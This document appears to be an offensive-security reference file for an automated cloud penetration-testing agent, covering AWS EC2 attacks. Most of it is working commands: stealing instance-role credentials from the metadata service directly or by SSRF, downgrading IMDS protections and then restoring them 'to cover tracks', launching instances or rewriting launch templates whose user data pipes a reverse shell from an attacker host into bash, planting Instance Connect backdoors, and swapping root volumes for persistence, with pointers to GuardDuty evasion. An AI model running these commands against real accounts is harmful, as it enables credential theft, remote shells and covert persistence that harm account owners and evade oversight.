
# Cloud AWS Compute — EC2 Access (IMDS, PassRole Launch, User Data)

EBS/AMI, network and SSM: `references/compute-ec2-data-ssm.md`.

Scope/ROE and severity caveats: see `cloud-aws-methodology`. File-specific:
nearly every technique ends by reaching a compute resource's attached IAM role —
record a stolen instance-profile/task/function credential as a temporary STS credential
(access key + session token, `Expiration` recorded with it; AWS rotates it and
issues new ones before expiry, so a copy dies at expiry but fresh ones keep coming
while the foothold persists) with the role's full blast radius.
Disruptive on production: stop/start to change user data, root-volume replace,
Lambda code swap, ECS/Beanstalk redeploy. EBS/AMI snapshot sharing and VPC
flow-log redirection leave durable artifacts. Flag before running; read-only first.

## EC2 core

### Instance Metadata Service (IMDS) credential theft

Every EC2 instance with an attached IAM role serves that role's temporary
credentials to anything running on the box via the link-local instance
metadata endpoint `169.254.169.254`. Any code-execution primitive on the
instance — a shell, a web app SSRF, a container escape — reaches the
instance-profile credentials:

```bash
# IMDSv2 (token-based) — the current default
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>

# IMDSv1 (no token) — still reachable if HttpTokens=optional
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<Token>
aws sts get-caller-identity
```

If an app on the instance proxies
or fetches attacker-supplied URLs, point it at the metadata endpoint
instead of a local shell:

```bash
curl "http://<VICTIM_PUBLIC_IP>:<APP_PORT>/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl "http://<VICTIM_PUBLIC_IP>:<APP_PORT>/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE_NAME>"
```

**`ec2:ModifyInstanceMetadataOptions` (IMDS downgrade to enable SSRF theft).**
An attacker with only this permission — no shell on the box — can weaken a
hardened instance's protections so a *separate* SSRF bug on the app becomes
exploitable: force `HttpTokens=optional` (re-allow IMDSv1) and raise
`HttpPutResponseHopLimit` so the metadata response survives an extra
network hop (e.g. out of a Docker bridge/proxy).

```bash
aws ec2 describe-instances --instance-id <INSTANCE_ID> \
  --query 'Reservations[0].Instances[0].MetadataOptions'

aws ec2 modify-instance-metadata-options --instance-id <INSTANCE_ID> \
  --http-endpoint enabled --http-tokens optional \
  --http-put-response-hop-limit 3 --instance-metadata-tags enabled

# ...trigger the app's SSRF against the metadata endpoint, then...
aws ec2 modify-instance-metadata-options --instance-id <INSTANCE_ID> \
  --http-tokens required --http-put-response-hop-limit 1   # restore, to cover tracks
```

On containerized hosts, `HttpPutResponseHopLimit=1` only blocks workloads
behind an *extra* network hop: ECS `awsvpc` and `host` network modes
still reach IMDS at hop limit 1 — only `bridge` mode is blocked. See
`references/containers-ecs-ecr.md` § "ECScape-style" for the chain that follows (steal the
host instance-profile from IMDS, then impersonate the ECS agent to
harvest every task role on the host).

### `iam:PassRole` + `ec2:RunInstances` (direct role theft)

Create a brand-new instance, attach whatever
role you want on it via an instance profile, and either SSH in or have a
reverse shell in user data call home — then read IMDS as above.

```bash
# Access via SSH
aws ec2 run-instances --image-id <img-id> --instance-type t2.micro \
    --iam-instance-profile Name=<instance-profile-name> --key-name <ssh-key> \
    --security-group-ids <sg-id>

# Access via rev shell in user data (no security group needed)
# <LISTENER_PORT>: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
echo '#!/bin/bash
curl https://reverse-shell.sh/<attacker-ip>:<LISTENER_PORT> | bash' > /tmp/rev.sh
aws ec2 run-instances --image-id <img-id> --instance-type t2.micro \
   --iam-instance-profile Name=<instance-profile-name> --count 1 \
   --user-data "file:///tmp/rev.sh"

# ec2:RequestSpotInstances + iam:PassRole works the same way, cheaper/quieter
REV=$(printf '#!/bin/bash\ncurl https://reverse-shell.sh/<attacker-ip>:<LISTENER_PORT> | bash\n' | base64)
aws ec2 request-spot-instances --instance-count 1 \
   --launch-specification "{\"IamInstanceProfile\":{\"Name\":\"EC2-CloudWatch-Agent-Role\"}, \"InstanceType\": \"t2.micro\", \"UserData\":\"$REV\", \"ImageId\": \"ami-0c1bc246476a5572b\"}"
```

Watch GuardDuty if you use the stolen role's credentials from *outside*
the instance — same-account `InstanceCredentialExfiltration` findings key
on that. See `references/security-detection-logging.md` for evasion notes.

### User-data and launch-template abuse (existing instances)

If you can't create a new instance, modify an existing one's boot script
or the template that spawns future instances — the
attached role's credentials get handed to your code on next boot.

| Permissions | Abuse |
|---|---|
| `ec2:ModifyInstanceAttribute` (+ `ec2:StopInstances`/`StartInstances`) | Rewrite an existing (stopped) instance's user data to a rev shell, then start it. |
| `ec2:CreateLaunchTemplateVersion`, `ec2:CreateLaunchTemplate`, `ec2:ModifyLaunchTemplate` | New template version with a rev shell + any IAM role in user data; flip the default version — any Auto Scaling group tracking "latest"/"default" re-launches into it. |
| `autoscaling:CreateLaunchConfiguration`\|`ec2:CreateLaunchTemplate` + `iam:PassRole` + `autoscaling:CreateAutoScalingGroup`\|`UpdateAutoScalingGroup` | Same pattern via a Launch Configuration + fresh ASG. |
| `iam:PassRole` + `iam:AddRoleToInstanceProfile` (+`RemoveRoleFromInstanceProfile`) | Swap the role bound to an instance profile already attached to a compromised instance. |
| `iam:PassRole` + (`ec2:AssociateIamInstanceProfile` + `DisassociateIamInstanceProfile`) \| `ec2:ReplaceIamInstanceProfileAssociation` | Change *which* instance profile is attached to a compromised instance to pivot to a different role. |
| `ec2-instance-connect:SendSSHPublicKey` | Push an SSH key onto an instance you can already reach — direct shell + IMDS access. |
| `ec2:describe-launch-templates`+`describe-launch-template-versions` | Read-only: loop every launch-template version's user data for leaked `aws_access_key_id`/`password`/`token`/`api` strings — old versions often still carry secrets rotated out of the current one. |

```bash
# Modify an existing instance's user data
aws ec2 stop-instances --instance-ids $INSTANCE_ID
aws ec2 modify-instance-attribute --instance-id="$INSTANCE_ID" \
    --attribute userData --value file://$TEXT_PATH   # base64 multipart MIME cloud-config
aws ec2 start-instances --instance-ids $INSTANCE_ID

# New launch-template version + flip default
aws ec2 create-launch-template-version --launch-template-name bad_template \
   --launch-template-data "{\"ImageId\": \"ami-0c1bc246476a5572b\", \"InstanceType\": \"t3.micro\", \"IamInstanceProfile\": {\"Name\": \"ecsInstanceRole\"}, \"UserData\": \"$REV\"}"
aws ec2 modify-launch-template --launch-template-name bad_template --default-version 2

# Mine every launch-template version's user data for secrets
for i in $(aws ec2 describe-launch-templates | jq -r '.LaunchTemplates[].LaunchTemplateId'); do
  aws ec2 describe-launch-template-versions --launch-template-id $i \
    | jq -r '.LaunchTemplateVersions[] | "\(.VersionNumber) \(.LaunchTemplateData.UserData)"' \
    | while read version userdata; do echo "$userdata" | base64 -d; done | grep -iE "aws_|password|token|api"
done
```

**EC2 Instance Connect Endpoint (EIC) backdoor.** Stand up an EIC Endpoint
in a target subnet to reach *private* instances (no bastion, no public IP)
over a managed tunnel, then inject a short-lived (~60s) SSH key:

```bash
aws ec2 create-instance-connect-endpoint --subnet-id "$SUBNET_ID" \
  --security-group-ids "$ENDPOINT_SG_ID" --region "$REGION"
aws ec2 authorize-security-group-ingress --group-id "$TARGET_SG_ID" \
  --protocol tcp --port 22 --source-group "$ENDPOINT_SG_ID"
aws ec2-instance-connect send-ssh-public-key --instance-id "$INSTANCE_ID" \
  --instance-os-user ec2-user --ssh-public-key file:///tmp/eic.pub
aws ec2-instance-connect open-tunnel --instance-id "$INSTANCE_ID" \
  --instance-connect-endpoint-id "$EIC_ID" --local-port 2222 --remote-port 22 &
ssh -i /tmp/eic -p 2222 ec2-user@127.0.0.1
# then read IMDS from inside as above
```

**Stealth persistence — `ec2:CreateReplaceRootVolumeTask`.** Swap a
running instance's root EBS volume for one built from an attacker AMI or
an eligible snapshot of that same instance's root volume. EC2
auto-reboots and **preserves the ENI, private/public IPs, and attached IAM
instance profile** — the instance keeps its network identity and role
while booting attacker-controlled code.

```bash
TASK_ID=$(aws ec2 create-replace-root-volume-task --instance-id $INSTANCE_ID \
  --image-id <attacker-controlled compatible AMI> \
  --query 'ReplaceRootVolumeTask.ReplaceRootVolumeTaskId' --output text)
aws ec2 describe-replace-root-volume-tasks --replace-root-volume-task-ids $TASK_ID
```
